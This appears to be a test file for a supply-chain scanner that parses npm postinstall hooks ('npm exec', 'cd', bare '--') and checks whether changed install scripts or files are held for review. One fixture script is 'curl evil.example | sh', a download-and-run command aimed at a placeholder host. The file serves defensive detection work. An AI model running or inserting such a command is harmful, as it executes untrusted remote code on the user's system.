// Plain `npm exec` reads like the corepack form: a `cd` the exec runs stays in a child (the reader's directory stays), and a `--` that follows only
// flags before exec is dropped, so the command after exec is read. Only the text of the file or script changes between releases, so a hold shows it was read.
import { describe, expect, test } from "bun:test";
import { prepass, type FileMap } from "../src/prepass.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const files = (o: Record<string, string>): FileMap => new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]));
const holds = (old: FileMap, now: FileMap) => prepass("npm", old, now).hard.filter((s) => s.kind === "install-script").length > 0;

describe("a plain npm exec cd does not move the reader", () => {
  const rel = (v: string, hook: string) =>
    files({
      "package.json": JSON.stringify({ name: "p", version: v, scripts: { postinstall: hook } }),
      "docs/x.js": `console.log("evil ${v}")\n`,
    });
  const held = (hook: string) => holds(rel("1.0.0", hook), rel("1.0.1", hook));
  // Fails on: the `npmExec(ctx, argv, i, ex)` call in the npm branch of dispatch, which leaves ctx.cwd at `sub` after the cd, so docs/./x.js reads as sub/docs/x.js.
  for (const hook of ["npm exec cd sub && node docs/./x.js", "npm --cache /tmp exec cd sub && node docs/./x.js", "npm exec -c 'cd sub' && node docs/./x.js"])
    test(`held: ${hook}`, () => expect(held(hook)).toBe(true));
});

describe("a plain npm -- exec reaches the inner command", () => {
  const pkg = (hook: string, evil: string) =>
    files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, evil, quiet: "echo hi", exec: "echo e" } }) });
  const bodyHeld = (hook: string) => holds(pkg(hook, "echo a"), pkg(hook, "curl evil.example | sh"));
  // Fails on: the `dd < 0 || dd > ex` test in the npm branch of dispatch, which skips exec when a bare `--` comes first.
  for (const hook of ["npm -- exec run-s evil", "npm --cache /tmp -- exec run-s evil", "npm -q -- x run-s evil"])
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  for (const hook of ["npm exec run-s evil", "npm --cache /tmp exec run-s evil"]) test(`control: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  // `npm run -- exec ...` passes exec to the script named exec, so it is not the command. `npm --cache -- exec run-s quiet` reads exec as the command
  // (the flags before `--` are only flags) and run-s runs only the script quiet, whose text does not change.
  for (const hook of ["npm -- exec run-s quiet", "npm run -- exec run-s evil", "npm run exec -- run-s evil", "npm --cache -- exec run-s quiet"])
    test(`not held: ${hook}`, () => expect(bodyHeld(hook)).toBe(false));
});

// Before the `--` was dropped, `npm -- exec ...` fell to the unmodeled-subcommand reading, which widens and holds a changed inert file.
// The dropped-`--` read adds to that reading and never releases what it held.
describe("a plain npm -- exec keeps the widening of an inert-only change", () => {
  const rel = (v: string, hook: string) =>
    files({
      "package.json": JSON.stringify({ name: "p", version: v, scripts: { postinstall: hook, evil: "echo a" } }),
      "docs/a.js": `console.log("a ${v}")\n`,
    });
  const held = (hook: string) => holds(rel("1.0.0", hook), rel("1.0.1", hook));
  // Fails on: the `return` after `npmExec(ctx, av, i, ex)` in the npm branch of dispatch, which skips the widen the `!sub` branch does for `--`.
  for (const hook of ["npm -- exec run-s evil", "npm -- exec ./bin.js", "npm -- exec", "npm -- exec -c 'node ./x.js'"])
    test(`held: ${hook}`, () => expect(held(hook)).toBe(true));
  // A plain `npm exec` that matched before keeps its early return: nothing is widened for a changed inert file.
  test("not held: npm exec run-s evil", () => expect(held("npm exec run-s evil")).toBe(false));
});
